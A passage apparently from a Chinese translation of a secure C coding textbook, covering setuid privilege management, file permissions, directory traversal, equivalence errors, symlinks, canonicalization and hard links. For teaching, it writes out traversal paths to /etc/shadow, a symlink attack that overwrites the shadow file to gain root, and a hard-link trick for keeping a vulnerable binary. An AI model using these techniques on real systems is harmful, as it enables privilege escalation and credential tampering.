09 exit(-1);
10
11 }
```

setuid 程序存在重大风险，因为它们可以执行文件所有者被允许执行的任何操作，如果所有者是 root，那么任何操作都是可能的。编写 setuid 程序时，必须确保不为不可信用户采取行动，也不向不可信用户返回特权信息。还要确保遵循最小特权原则，在不再需要 root 特权时将 EUID 更改为 RUID。

使 setuid 程序特别危险的是，它们由用户运行，并在用户（例如攻击者）控制文件描述符、参数、环境变量、当前工作目录、资源限制、定时器和信号的环境中运行。受控项目列表在不同 UNIX 版本中有所不同，因此很难编写清理所有内容的可移植代码。因此，setuid 程序一直是许多可本地利用漏洞的根源。

示例 8.2 中示例 ping 实现的程序片段创建一个原始套接字，然后永久放弃特权。最小特权原则建议尽早执行特权操作，然后尽快永久放弃特权。本示例中使用的 setuid(getuid()) 惯用法通过将调用进程的 RUID、EUID 和保存的 set-user-ID 设置为 RUID，以永久放弃特权的目的——有效地防止进程重新获得提升的特权。

但是，其他情况要求程序暂时放弃特权，然后稍后恢复。以邮件传输代理（MTA）为例，它接受来自一个（不可信的，可能是远程）用户的消息，并将其投递到另一个用户的邮箱（由该用户拥有的文件）。该程序需要是一个长期运行的服务，接受本地用户提交的文件，并且为了访问控制和计费，知道哪个 UID（和 GID）提交了每个文件。因为 MTA 必须写入不同用户拥有的邮箱，所以它需要以 root 特权运行。但是，在以提升特权运行时在共享或用户目录中工作非常危险，因为程序很容易被诱骗在特权文件上执行操作。为了安全地写入不同用户拥有的邮箱，MTA 在执行这些操作之前会暂时假冒普通用户的身份。这还允许 MTA 最小化以 root 身份运行的时间，但仍能在以后重新获得 root 特权。

在这种情况下，特权管理解决方案是 MTA 可执行文件由 root 拥有，并且在可执行进程映像文件上设置了 set-user-ID-on-execution 位。此解决方案允许 MTA 以高于调用用户的特权运行。因此，set-user-ID-root 程序常用于密码、邮件消息、打印机数据、cron 脚本以及其他需要由用户调用但执行特权操作的程序。

要在 set-user-ID-root 程序中暂时放弃特权，可以从 EUID 中移除特权 UID 并将其存储在 SSUID 中，以便以后从中恢复，如示例 8.3 所示。

### 示例 8.3. 暂时放弃特权

单击此处查看代码图像

```
1 /* perform a restricted operation */
2 setup_secret();
3 uid_t uid = /* unprivileged user */
4 /* Drop privileges temporarily to uid */
5 if (setresuid( -1, uid, geteuid()) < 0) {
6 /* handle error */
7 }
8 /* continue with general processing */
9 some_other_loop();
```

要恢复特权，可以将 EUID 设置为 SSUID，如示例 8.4 所示。





## 示例 8.4. 恢复特权

单击此处查看代码图像

```
01 /* perform unprivileged operation */
02 some_other_loop();
03
04 /* Restore dropped privileges.
05 Assumes SUID is elevated */
06 uid_t uid, euid, suid;
07 if (getresuid(&ruid, &euid, &suid) < 0) {
08 /* handle error */
09 }
10 if (setresuid(-1, suid, -1) < 0) {
11 /* handle error */
12 }
13 /* continue with privileged processing */
14 setup_secret();
```

要永久放弃特权，可以从 EUID 和 SUID 中删除特权 UID，之后将不可能恢复提升的特权，如示例 8.5 所示。

## 示例 8.5. 永久放弃特权

单击此处查看代码图像

```
01 /* perform a restricted operation */
02 setup_secret();
03
04 /* Drop privileges permanently.
05 * Assumes RUID is unprivileged
06 */
07 if (setresuid(getuid(), getuid(), getuid()) < 0) {
08 /* handle error */
09 }
10 /* continue with general processing */
11 some_other_loop();
```

setgid()、setegid() 和 setresgid() 函数与 setuid()、seteuid() 和 setresuid() 函数具有类似语义，但作用于组 ID。有些程序同时设置了执行时设置用户 ID 和执行时设置组 ID 位，但更常见的是程序仅设置了执行时设置组 ID 位。

如果程序同时设置了执行时设置用户 ID 和执行时设置组 ID 位，则提升的组特权也必须放弃，如示例 8.6 所示。

## 示例 8.6. 放弃提升的组特权

单击此处查看代码图像

```
01 /* perform a restricted operation */
02 setup_secret();
03
04 uid_t uid = /* unprivileged user */;
05 gid_t gid = /* unprivileged group */;
06
07 /* Drop privileges temporarily to uid & gid */
08 if (setresgid(-1, gid, getegid()) < 0) {
09 /* handle error */
10 }
11 if (setresuid(-1, uid, geteuid()) < 0) {
12 /* handle error */
13 }
14 /* continue with general processing */
15 some_other_loop();
```

重要的是，必须按正确顺序放弃特权。示例 8.7 按错误顺序放弃了特权。

## 示例 8.7. 按错误顺序放弃特权

单击此处查看代码图像

```
1 if (setresuid(-1, uid, geteuid()) < 0) {
2   /* handle error */
3 }
4 if (setresgid(-1, gid, getegid()) < 0) {
5   /* will fail because EUID no longer 0! */
6 }
```

因为首先放弃了 root 特权，进程可能没有足够的特权来放弃组特权。EGID 为 0 并不意味着具有 root 特权，因此 `setresgid()` 表达式的结果取决于操作系统。有关更多信息，请参阅 _CERT C 安全编码标准_ [Seacord 2008]，“POS36-C. 在放弃特权时遵循正确的撤销顺序。”

你还必须确保放弃补充组特权。`setgroups()` 函数设置进程的补充组 ID。只有超级用户可以使用此函数。以下调用清除所有补充组：

```
setgroups(0, NULL);
```

## 补充组 ID

POSIX.1-1990 标准 [ISO/IEC/IEEE 9945:2009] 在补充组的处理上不一致。补充组 ID 的定义明确允许 EGID 包含在集合中，但 `setuid()` 和 `setgid()` 函数描述中的措辞指出：“调用进程的任何补充组 ID 都不会受这些函数调用的影响。” 在 `setgid()` 的情况下，这与定义相矛盾。

BSD 4.4 强制要求将 EGID 包含在补充集中（使 {NGROUPS_MAX} 的最小值为 1）。在该系统中，EGID 是补充组 ID 数组的第一个元素（没有单独的副本存储，对 EGID 的更改仅在补充组集中进行）。按照惯例，EGID 的初始值在数组中其他位置也有副本，以便在执行设置组 ID 程序时不会丢失初始值。

BSD 4.2、BSD 4.3 和 System V Release 4 将补充组 ID 定义为排除 EGID，并指定 EGID 不会更改补充组 ID 的集合。

在 POSIX 2008 中，EGID 与补充组 ID 集合正交，`getgroups()` 是否返回 EGID 由实现定义。如果 EGID 与补充组 ID 集合一起返回，那么对 EGID 的所有更改都会影响 `getgroups()` 返回的补充组集。`getgroups()` 返回的列表中可能会删除重复项。但是，如果 GID 包含在重复组 ID 集合中，则将 GID 设置为该值，再设置为不同值，不应将该值从补充组 ID 中删除。

特权程序中特权管理不当可能被攻击者利用，以以攻击者无权限的方式操纵文件。潜在后果包括读取特权文件（信息泄露）、截断文件、覆盖文件（其大小始终为 0）、向文件追加内容或更改文件权限。基本上，如果程序在执行该操作之前未能适当放弃特权，攻击者可以利用作为特权进程一部分执行的任何操作。其中许多漏洞都可能以某种方式导致攻击者完全控制机器。

本节讨论的每个特权管理函数在成功时返回 0。否则，返回 -1 并设置 `errno` 以指示错误。测试这些函数的返回值并在失败时采取适当措施至关重要。在移植 setuid 程序时，还可以使用 `getuid()`、`geteuid()` 和相关函数来验证 UID 值是否已正确设置。有关更多信息，请参阅 _CERT C 安全编码标准_ [Seacord 2008]，“POS37-C. 确保特权放弃成功。”

特权管理不当已导致众多漏洞。现有 API 复杂且不直观，并且在不同实现中有所不同。在管理特权时必须格外小心，因为此代码中几乎任何错误都会导致漏洞。

## 管理权限

管理进程特权只是方程的一半。另一半是管理文件权限。这部分是管理员的责任，部分是程序员的责任。

- Sendmail 是一个电子邮件路由系统，有着悠久的漏洞历史：
  - 警报 (TA06-081A)，“Sendmail 竞态条件漏洞，”2006 年 3 月 22 日
  - CERT 建议 CA-2003-25，“Sendmail 中的缓冲区溢出，”2003 年 9 月 18 日
  - CERT 建议 CA-2003-12，“Sendmail 中的缓冲区溢出，”2003 年 3 月 29 日
  - CERT 建议 CA-2003-07，“Sendmail 中的远程缓冲区溢出，”2003 年 3 月 3 日
  - CERT 建议 CA-1997-05，“Sendmail 8.8.3 和 8.8.4 版本中的 MIME 转换缓冲区溢出，”1997 年 1 月 28 日
  - CERT 建议 CA-1996-25，“Sendmail 组权限漏洞，”1996 年 12 月 10 日
  - CERT 建议 CA-1996-24，“Sendmail 守护进程模式漏洞，”1996 年 11 月 21 日
  - CERT 建议 CA-1996-20，“Sendmail 漏洞，”1996 年 9 月 18 日

由于这一历史，Sendmail 现在对其读取或写入的文件的模式非常讲究。例如，它拒绝读取具有组写权限或位于组可写目录中的文件，理由是这些文件可能已被所有者以外的人篡改。

## 安全目录

当目录由特定用户可写时，该用户可以重命名该目录中所在的目录和文件。例如，假设你想将敏感数据存储在将放置到目录 /home/myhome/stuff/securestuff 的文件中。如果目录 /home/myhome/stuff 由另一个用户可写，该用户可以重命名目录 securestuff。结果将是你的程序将不再能找到包含其敏感数据的文件。

在大多数情况下，安全目录是指除了用户或可能的管理员之外，没有人能够创建、重命名、删除或以其他方式操纵文件的目录。其他用户可以读取或搜索目录，但通常不得以任何方式修改目录的内容。例如，其他用户不得能够删除或重命名安全目录及所有更高级目录的父目录中他们不拥有的文件。创建新文件以及删除或重命名他们拥有的文件是允许的。在安全目录中执行文件操作消除了攻击者可能篡改文件或文件系统以利用程序中文件系统漏洞的可能性。

这些漏洞通常存在是因为文件名与实际文件之间存在松散绑定（请参阅 _CERT C 安全编码标准_ [Seacord 2008]，“FIO01-C. 谨慎使用使用文件名进行标识的函数”）。在某些情况下，文件操作可以且应该安全地执行。在其他情况下，确保安全文件操作的唯一方法是在安全目录中执行该操作。

要创建安全目录，请确保目录及其上方的所有目录都由用户或超级用户拥有，其他用户不可写，并且任何其他用户都不得删除或重命名。 _CERT C 安全编码标准_ [Seacord 2008]，“FIO15-C. 确保文件操作在安全目录中执行，”提供了有关在安全目录中操作的更多信息。

## 新创建文件的权限

创建文件时，权限应仅限于所有者。C 标准除了附录 K 中“悄悄加入”的概念外，没有权限的概念。C 标准和 POSIX 标准都未定义由 fopen() 打开的文件的默认权限。

在 POSIX 上，操作系统为每个进程存储一个名为 umask 的值，在代表进程创建新文件时使用。umask 用于禁用用于创建文件的系统调用可能指定的权限位。umask 仅在文件或目录创建时应用——它会在调用以下函数时关闭 mode 参数中提供的权限位：open()、openat()、creat()、mkdir()、mkdirat()、mkfifo()、mkfifoat()、mknod()、mknodat()、mq_open() 和 sem_open()。chmod() 和 fchmod() 函数不受 umask 设置的影响。

操作系统通过计算 umask 的逆值与进程请求的权限的交集来确定访问权限。在图 8.8 中，正在以模式 777 打开文件，这是完全开放的权限。umask 022 被取反，然后与模式进行 AND 运算。结果是 umask 在原始模式中指定的权限位被关闭，在此情况下导致文件权限为 755，并不允许“组”或“其他”写入文件。





![](img/306ff08bf9633cc820247ee762b7c9da_262_0.png)

### 图 8.8. 使用 umask 限制文件权限

进程创建时，会从其父进程继承 umask 值。通常，当用户登录时，shell 会设置默认 umask 为

- 022（禁用组和其他用户的写入位），或
- 002（禁用其他用户的写入位）

用户可以更改 umask。当然，用户设置的 umask 值绝不应被信任为合适。

C 标准的 fopen() 函数不允许指定新文件的权限，并且，如前所述，C 标准和 POSIX 标准都未定义文件的默认权限。大多数实现默认为 0666。

修改此行为的唯一方法是要么在调用 fopen() 之前设置 umask，要么在文件创建后调用 fchmod()。在文件创建后使用 fchmod() 更改文件权限不是个好主意，因为它会引入竞争条件。例如，攻击者可以在文件创建后但权限修改前访问该文件。正确的解决方案是在创建文件之前修改 umask：

单击此处查看代码图像

```
1 mode_t old_mask = umask(~S_IRUSR);
2 FILE *fout = fopen("fred", "w");
3 /* ... */
4 fclose(fout);
```

C 标准和 POSIX 标准都未指定这两个函数之间的交互。因此，此行为是实现定义的，您需要在自己的实现上验证此行为。

C 标准附录 K，“边界检查接口”，也定义了 fopen_s() 函数。标准要求，在创建用于写入的文件时，fopen_s() 使用一种文件权限，以防止其他用户访问该文件，只要操作系统支持。可以使用 umask 创建具有系统默认文件访问权限的文件。这些权限与文件由 fopen() 创建时应具有的权限相同。

例如，如果文件 fred 不存在，以下语句：

```
if (err = fopen_s(&fd, "fred", "w") != 0)
```

创建文件 fred，该文件仅当前用户可访问。

POSIX open() 函数提供一个可选的第三个参数，用于指定创建文件时使用的权限。

例如，如果文件 fred 尚不存在，以下语句：

```
fd = open("fred", O_RDWR|O_CREAT|O_EXCL, S_IRUSR);
```

以用户读取权限创建文件 fred 用于写入。open() 函数返回指定文件的文件描述符，该描述符是该进程当前未打开的最低文件描述符。

其他函数，例如 POSIX mkstemp() 函数，也可以创建新文件。在 POSIX 2008 之前，mkstemp() 需要调用 umask() 来限制创建权限。从 POSIX 2008 开始，mkstemp() 函数创建文件，就好像通过以下对 open() 的调用一样：

```
1 open(
2     filename,
3     O_RDWR|O_CREAT|O_EXCL,
4     S_IRUSR|S_IWUSR
)
```

POSIX 2008 版本的 `mkstemp()` 函数还受 `umask()` 函数的进一步限制。

有关更多信息，请参阅 _CERT C 安全编码标准_ [Seacord 2008]，“FIO03-C. 不要对 `fopen()` 和文件创建做出假设。”

### 8.4. 文件标识

许多与文件相关的安全漏洞源于程序访问非预期的文件对象，因为文件名与底层文件对象的绑定仅是松散的。文件名不提供关于文件对象本身性质的信息。此外，文件名与文件对象的绑定在每次用于操作时都会重新排列。文件描述符和文件指针由操作系统绑定到底层文件对象。_CERT C 安全编码标准_ [Seacord 2008]，“FIO01-C. 使用使用文件名进行标识的函数时要小心，”进一步描述了此问题。

第 8.1 节，“文件 I/O 基础，”描述了绝对路径名和相对路径名的用法，并还指出多个路径名可能解析为同一文件。执行_路径名解析_以将路径名解析为文件层次结构中的特定文件。路径名中的每个文件名都位于其前身指定的目录中。对于绝对路径名（以斜杠开头的路径名，路径名中第一个文件名的前身是进程的根目录。对于相对路径名，路径名中第一个文件名的前身是进程的当前工作目录。例如，在路径名片段 `a/b` 中，文件 `b` 位于目录 `a` 中。如果在指定目录中找不到特定命名的文件，则路径名解析失败。

### 目录遍历

在目录中，特殊文件名 "." 指目录本身，".." 指目录的父目录。作为特例，在根目录中，"." 可能指根目录本身。在 Windows 系统上，也可以提供驱动器号（例如，`c:`），以及其他特殊文件名，例如 "..."——它相当于 "../.."。

当程序在没有足够验证的情况下对路径名（通常由用户提供）进行操作时，就会产生目录遍历漏洞。例如，程序可能要求所有操作的文件都只位于 `/home` 中，但验证路径名是否解析为 `/home` 内的文件比看起来更棘手。

在没有适当验证的情况下接受 `../` 形式的输入可能允许攻击者遍历文件系统以访问任意文件。例如，以下路径：

```
/home/../etc/shadow
```

解析为

```
/etc/shadow
```

VU#210409 [Lanza 2003] 描述了一个涉及 FTP 客户端目录遍历漏洞的现实世界漏洞示例。攻击者可以诱骗受影响 FTP 客户端的用户在客户端文件系统上创建或覆盖文件。要利用这些漏洞，攻击者必须说服 FTP 客户端用户访问包含精心制作文件名的文件的特定 FTP 服务器。当受影响的 FTP 客户端尝试下载其中一个文件时，精心制作的文件名会导致客户端将下载的文件写入文件名指定的位置，而不是受害用户指定的位置。示例 8.8 中的 FTP 会话演示了该漏洞。

### 示例 8.8. FTP 会话中的目录遍历漏洞

单击此处查看代码图像

```
CLIENT> CONNECT server
220 FTP4ALL FTP server ready. Time is Tue Oct 01, 2002 20:59.
Name (server:username): test
331 Password required for test.
Password:
230-Welcome, test - Last logged in Tue Oct 01, 2002 20:15 !
CLIENT> pwd
257 "/" is current directory.
CLIENT> ls -l
200 PORT command successful.
150 Opening ASCII mode data connection for /bin/ls.
total 1
-rw-r----- 0 nobody nogroup 0 Oct 01 20:11 .../FAKEME5.txt
-rw-r----- 0 nobody nogroup 0 Oct 01 20:11 ..././FAKEME2.txt
-rw-r----- 0 nobody nogroup 0 Oct 01 20:11 .../FAKEME1.txt
-rw-r----- 0 nobody nogroup 0 Oct 01 20:11 ..././FAKEME4.txt
-rw-r----- 0 nobody nogroup 0 Oct 01 20:11 .../FAKEME3.txt
-rw-r----- 0 nobody nogroup 0 Oct 01 20:11 /tmp/ftptest/FAKEME6.txt
-rw-r----- 0 nobody nogroup 0 Oct 01 20:11 C:\temp\FAKEME7.txt
-rw-r----- 0 nobody nogroup 54 Oct 01 20:10 FAKEFILE.txt
-rw-r----- 0 nobody nogroup 0 Oct 01 20:10 misc.txt
226 Directory listing completed.
CLIENT> GET *.txt
Opening ASCII data connection for FAKEFILE.txt...
Saving as "FAKEFILE.txt"
Opening ASCII data connection for ..././FAKEME2.txt...
Saving as "..././FAKEME2.txt"
Opening ASCII data connection for /tmp/ftptest/FAKEME6.txt...
Saving as "/tmp/ftptest/FAKEME6.txt"
```

易受攻击的客户端会将文件保存在用户当前工作目录之外。表 8.2 列出了一些易受攻击的产品，并指定了它们易受攻击的目录遍历攻击。毫不奇怪的是，所有易受攻击的客户端（均为 UNIX 客户端）都不易受利用 Windows 特定机制的目录遍历攻击的影响。

### 表 8.2. 易受攻击的产品

| 产品 | ../ | ..\\ | C: | /path | ... |
|---|---|---|---|---|---|
| wget 1.8.1 | ⚠️ | 😊 | 😊 | ⚠️ | 😊 |
| wget 1.7.1 | ⚠️ | 😊 | 😊 | 😊<sup>b</sup> | 😊 |
| OpenBSD 3.0 FTP | ⚠️ | 😊<sup>c</sup> | 😊<sup>c</sup> | ⚠️ | 😊 |
| Solaris 2.6, 2.7 FTP | ⚠️ | 😊 | 😊 | ⚠️ | 😊 |

a 仅在使用 -nH 选项（“禁用带主机前缀的目录”）时。
b 在当前目录中创建子目录。
c 将文件安装在当前目录中。

许多特权应用程序动态构建包含用户提供数据的路径名。

例如，假设以下程序片段作为特权进程的一部分执行，用于操作特定目录中的文件：

单击此处查看代码图像

```
1 const char *safepath = "/usr/lib/safefile/";
2 size_t spl = strlen(safepath);
3 if (!strncmp(fn, safepath, spl)) {
4 process_libfile(fn);
5 }
6 else abort();
```

如果此程序从不可信源（例如用户）获取文件名参数 fn，攻击者可以通过提供诸如以下文件名来绕过这些检查：

```
/usr/lib/safefiles/../../../etc/shadow
```

清理机制可以删除可能用于目录遍历攻击的特殊文件名，例如 "." 和 ".."。但是，攻击者可以尝试欺骗清理机制将数据清理为危险形式。例如，假设攻击者在文件名中注入 ".."（例如，sensi..tivefile），而清理机制删除该字符，导致有效名称 sensitivefile。如果现在假设输入数据是安全的，则文件可能会被泄露。因此，如果执行不正确，清理可能无效或危险。假设 replace() 函数将作为第一个参数传递的路径名中第二个参数的每个出现替换为第三个参数，以下是消除目录遍历漏洞的不良数据清理技术示例：

尝试通过以下调用剥除 "../"：



path = replace(path, "../", "");

会将形如 ".../.../" 的输入转换为 ".../."。尝试使用以下调用序列来剔除 ".../" 和 "./"：

```
path = replace(path, "../", "");
path = replace(path, "./", "");
```

会将形如 ".../.../.../.../" 的输入转换为 ".../."。

统一资源定位符（URL）可能包含主机和路径名，例如：

```
http://host.name/path/name/file
```

许多 Web 服务器使用操作系统来解析路径名。在这种情况下，"." 和 ".." 可以嵌入到 URL 中。相对路径名也同样适用，硬链接和符号链接也是如此，这些内容将在本节后面描述。

## 等价错误

路径等价漏洞发生在攻击者为资源提供一个不同但等价的名称以绕过安全检查时。做到这一点的方式有很多种，其中许多经常被忽略。例如，路径名末尾的文件分隔字符可能会绕过不预期该字符的访问规则，导致服务器在通常不会提供文件的情况下提供该文件。

EServ 受密码保护的文件访问漏洞（CVE-2002-0112）是等价错误的结果。该漏洞允许攻击者构建一个 Web 请求，通过在 URL 中包含特殊文件名 "." 来访问 Web 服务器上受保护目录的内容：

```
http://host./admin/
```

这在功能上等同于

```
http://host/admin/
```

但不幸的是，在这种情况下，它绕过了验证。

另一大类等价错误来自大小写敏感性问题。例如，Macintosh HFS+ 不区分大小写，因此

```
/home/PRIVATE == /home/private
```

不幸的是，Apache 目录访问控制区分大小写，因为它是为 UFS 设计的（CAN-2001-0766），因此

```
/home/PRIVATE != /home/private
```

这是一个很好的等价错误示例，该错误发生是因为开发人员假设了特定的操作系统和文件系统，而没有考虑其他操作环境。类似的等价错误涉及 Apple 文件系统分支。HFS 和 HFS+ 是 Apple 计算机上的传统文件系统。在 HFS 中，数据分支和资源分支用于存储关于文件的信息。数据分支提供文件的内容，资源分支存储元数据，例如文件类型。资源分支在文件系统中按以下方式访问：

```
sample.txt/..namedfork/rsrc
```

数据分支在文件系统中按以下方式访问：

```
sample.txt/..namedfork/data
```

该字符串等同于 sample.txt，可用于绕过识别数据分支的操作系统上的访问控制。例如，CVE-2004-1084 描述了在 Apple HFS+ 文件系统上运行的 Apache 中的一个漏洞，远程攻击者可能能够直接访问文件数据或资源分支内容。这可能允许攻击者，例如，读取 PHP、Perl 以及其他用服务器端脚本语言编写的程序的源代码，从而导致未经授权的信息泄露。

其他等价错误包括前导或尾随空白、前导或尾随文件分隔字符、内部空格（例如，文件名）或星号通配符（例如，pathname*）。

## 符号链接

符号链接是文件共享的便捷解决方案。符号链接通常根据 POSIX symlink() 系统调用被称为 "symlinks"。创建 symlink 会创建一个具有唯一 i-node 的新文件。符号链接是包含实际文件路径名的特殊文件。

图 8.9 说明了一个符号链接示例。在此示例中，i-node 为 1000 的目录包含两个文件条目。第一个文件条目是 fred1.txt，它引用 i-node 500，这是一个具有各种属性并包含某种数据的普通文件。第二个文件条目是 fred2.txt，它引用 i-node 1300，这是一个符号链接文件。符号链接是一个实际文件，但该文件仅包含对另一个文件的引用，该引用存储为文件路径的文本表示。理解此结构对于理解符号链接上函数的行为非常有帮助。

![](img/306ff08bf9633cc820247ee762b7c9da_266_0.png)

### 图 8.9. 符号链接

如果在路径名解析过程中遇到符号链接，则符号链接的内容将替换链接的名称。例如，路径名 /usr/tmp，其中 tmp 是指向 ../var/tmp 的符号链接，解析为 /usr/../var/tmp，进一步解析为 /var/tmp。

对符号链接的操作与对常规文件的操作行为类似，除非以下所有条件均为真：链接是路径名的最后一个组件，路径名没有尾随斜杠，并且该函数需要对符号链接本身进行操作。

以下函数对符号链接本身进行操作，而不是对其引用的文件进行操作：

- unlink() 删除符号链接文件
- lstat() 返回有关符号链接文件的信息
- lchown() 更改符号链接文件的用户和组
- readlink() 读取指定符号链接文件的内容
- rename() 重命名作为 from 参数指定的 symlink，或覆盖作为 to 参数指定的 symlink 文件

从 2008 年 1 月到 2009 年 3 月，美国国家漏洞数据库列出了至少 177 个与 symlink 相关的漏洞，这些漏洞允许攻击者创建或删除文件，或修改文件的内容或权限 [Chari 2009]。例如，假设以下代码作为带有有效 root 权限的 set-user-ID-root 程序运行：

单击此处查看代码图像

```
1 fd = open("/home/rcs/.conf", O_RDWR);
2 if (fd < 0) abort();
3 write(fd, userbuf, userlen);
```

还假设攻击者可以控制存储在 userbuf 中并在 write() 调用中写入的数据。攻击者创建一个从 .conf 到 /etc/shadow 身份验证文件的符号链接：

```
% cd /home/rcs
# ln -s /etc/shadow .conf
```

然后运行易受攻击的程序，该程序以 root 身份打开文件进行写入，并将攻击者控制的信息写入密码文件：

```
# runprog
```

此攻击可用于，例如，创建一个没有密码的新 root 帐户。然后攻击者可以使用 su 命令切换到 root 帐户以获取 root 访问权限：

```
# su
#
```

符号链接可以是强大的工具，无论是用于善还是用于恶。例如，您可以创建指向任意文件的链接，即使是在您无法看到的文件系统中，或者指向尚不存在的文件。Symlinks 可以链接到位于分区和磁盘边界之外的文件，并且 symlinks 在它们指向的文件被重命名、移动或删除后仍然存在。更改 symlink 可以更改正在使用的应用程序版本，甚至整个 Web 站点。

在安全目录（例如 /home/me）中，符号链接攻击不是问题（主目录通常默认设置为安全权限）。如果您在共享目录（例如 /tmp）中操作，或者在非安全目录中以提升的权限操作（例如以管理员身份运行防病毒程序），则存在风险。

## 规范化

与本节迄今涵盖的其他主题不同，规范化更多是一种解决方案而非问题，但前提是使用正确。如果您已仔细阅读本节至此，您应该知道路径名、目录名和文件名可能包含使验证变得困难且不准确的字符。此外，任何路径名组件都可以是符号链接，这进一步模糊了文件的实际位置或身份。

为了简化文件名验证，建议将名称翻译为其规范形式。规范形式是某事物的标准形式或表示。规范化是将名称的等价形式解析为单个标准名称的过程。例如，/usr/../home/rcs 等同于 /home/rcs，但 /home/rcs 是规范形式（假设 /home 不是 symlink）。

规范化文件名使验证路径、目录或文件名变得容易得多，因为它使名称比较更加容易。规范化还使防止本章讨论的许多文件识别漏洞（包括目录遍历和等价错误）变得容易得多。规范化还有助于验证包含 symlinks 的路径名，因为规范形式不包含 symlinks。

规范化文件名很困难，涉及对底层文件系统的理解。由于规范形式在不同操作系统和文件系统之间可能有所不同，因此最好使用特定于操作系统的机制进行规范化。CERT C 安全编码标准 [Seacord 2008]，“FIO02-C. 规范化来自不可信源的路径名”推荐此做法。

POSIX realpath() 函数可以帮助将路径名转换为其规范形式 [ISO/IEC/IEEE 9945:2009]：

> > realpath() 函数应从 file_name 指向的路径名推导出一个绝对路径名，该路径名指向同一文件，其解析不涉及 '.'、'..' 或符号链接。

还必须执行进一步验证，例如确保文件名中不出现两个连续斜杠或意外的特殊文件。

realpath() 函数的许多手册页都带有令人担忧的警告，例如来自 Linux Programmer's Manual [Linux 2008] 的警告：

> > 避免使用此函数。由于设计缺陷，该函数存在问题（除非使用非标准的 resolved_path == NULL 功能），否则无法确定输出缓冲区 resolved_path 的合适大小。根据 POSIX，大小为 PATH_MAX 的缓冲区足够，但 PATH_MAX 不一定是定义的常量，可能需要使用 pathconf(3) 获取。询问 pathconf(3) 也无济于事，因为一方面 POSIX 警告 pathconf(3) 的结果可能非常大且不适合用于 malloc 内存，另一方面 pathconf(3) 可能返回 -1 以表示 PATH_MAX 没有界限。

libecb 和 libcs 实现包含缓冲区溢出（已在 libc-5.4.13 中修复）。因此，像 mount(8) 这样的 set-user-ID 程序需要一个私有版本。

realpath() 函数在 POSIX.1-2008 中进行了更改。POSIX 的旧版本在 resolved_name 为空指针的情况下允许实现定义的行为。当前 POSIX 修订版和许多当前实现（包括 GNU C 库 [glibc] 和 Linux）在为该参数使用空指针时分配内存以保存解析的名称。





以下语句可用于有条件地包含依赖于此修订形式的 `realpath()` 函数的代码：

```
#if _POSIX_VERSION >= 200809L || defined (linux)
```

因此，尽管有令人担忧的警告，但在支持该功能的系统上，将 `resolved_name` 赋值为 `NULL` 调用 `realpath()` 是安全的。

同样，只要 `PATH_MAX` 在 `<limits.h>` 中定义为常量，将非空 `resolved_path` 传递给 `realpath()` 也是安全的。在这种情况下，`realpath()` 函数期望 `resolved_path` 指向一个足够大的字符数组，以容纳规范化后的路径。如果定义了 `PATH_MAX`，请分配大小为 `PATH_MAX` 的缓冲区来保存 `realpath()` 的结果。

仍需小心，避免通过使用 `realpath()` 检查文件名而创建时间检查-时间使用（TOCTOU）条件。

当 `PATH_MAX` 未定义为常量时，将非空 `resolved_path` 传递给 `realpath()` 函数是不安全的。POSIX.1-2008 实际上禁止此类 `realpath()` 用法 [ISO/IEC/IEEE 9945:2009]:

如果 `resolved_name` 不是空指针，且 `PATH_MAX` 未在 `<limits.h>` 头文件中定义为常量，则行为未定义。

POSIX.1-2008 的理由解释了为什么此情况不安全 [ISO/IEC/IEEE 9945:2009]:

由于 `realpath()` 没有 `length` 参数，如果 `PATH_MAX` 未在 `<limits.h>` 中定义为常量，应用程序无法确定需要安全分配并传递给 `realpath()` 的缓冲区大小。从先前的 `pathconf()` 调用获得的 `PATH_MAX` 值在调用 `realpath()` 时已过时。因此，当 `PATH_MAX` 未在 `<limits.h>` 中定义时，使用 `realpath()` 的唯一可靠方法是为 `resolved_name` 传递空指针，以便 `realpath()` 分配必要大小的缓冲区。

`PATH_MAX` 在不同文件系统之间可能有所不同（这就是使用 `pathconf()` 而非 `sysconf()` 获取它的原因）。从先前的 `pathconf()` 调用获得的 `PATH_MAX` 值可能会失效，例如，如果路径中的某个目录被替换为指向不同文件系统的符号链接，或者在路径上的某个位置挂载了新文件系统。

规范化在验证规范路径名和打开文件之间存在固有的竞争条件。在此期间，规范路径名可能已被修改，可能不再引用有效文件。竞争条件在第 8.5 节中有更详细的介绍。您可以安全地使用规范路径名来确定引用的文件名是否位于安全目录中。

一般来说，文件名与文件之间存在非常松散的关联。避免基于路径、目录或文件名做出决策。特别是，不要因为资源的名称而信任其属性，也不要使用资源名称进行访问控制。不要使用文件名，而应使用基于操作系统的机制，例如 UNIX 文件权限、ACL 或其他访问控制技术。

在 Windows 中，规范化问题更加复杂，因为命名文件的方式多种多样，包括通用命名约定（UNC）共享、驱动器映射、短（8.3）名称、长名称、Unicode 名称、特殊文件、尾随点、正斜杠、反斜杠、快捷方式等等。最好的建议是尽量完全避免基于路径、目录或文件名做出决策（例如分支）[Howard 2002]。

## 硬链接

可以使用 `ln` 命令创建硬链接。例如，命令

```
ln /etc/shadow
```

会增加 `shadow` 文件 i 节点中的链接计数器，并在当前工作目录中创建新的目录项。

硬链接与原始目录项无法区分，但不能引用目录⁴或跨越文件系统。所有权和权限与 i 节点相关联，因此指向同一 i 节点的所有硬链接都具有相同的所有权和权限。图 8.10 说明了一个硬链接示例。此示例包含两个目录，其 i 节点分别为 1000 和 854。每个目录包含一个文件。第一个目录包含 i 节点为 500 的 `fred1.txt`。第二个目录包含 i 节点也为 500 的 `fred2.txt`。此图示表明原始文件与硬链接之间几乎没有或没有区别，且无法区分两者。

4. 一个显著的例外是 Mac OS X 10.5（Leopard）及更高版本，它们仅对目录使用硬链接来实现 Time Machine 备份机制。

![](img/306ff08bf9633cc820247ee762b7c9da_269_0.png)

图 8.10. 硬链接

除非删除对文件的所有引用，否则删除硬链接不会删除文件。引用可以是硬链接或打开的文件描述符；只有当链接计数器为 0 时，才能删除 i 节点（清除数据地址）。图 8.11 显示了一个使用硬链接共享的文件。在链接之前（a），所有者 C 拥有该文件，引用计数为 1。创建链接后（b），引用计数增加到 2。所有者删除文件后，引用计数减少到 1，因为所有者 B 仍对该文件有一个硬链接。有趣的是，除非删除所有硬链接，否则原始所有者无法释放磁盘配额。硬链接的这一特性已被用于利用漏洞。例如，多用户系统上的恶意用户得知该系统上的特权可执行文件存在漏洞，时间大约与系统管理员相同。知道系统管理员无疑会删除该可执行文件并安装程序的修补版本，恶意用户将创建指向该文件的硬链接。这样，当管理员删除文件时，他或她只删除指向文件的链接。恶意用户随后可以随意利用该漏洞。这是经验丰富的系统管理员使用安全删除命令的众多原因之一，该命令除了删除链接外，还会覆盖文件（通常多次）。

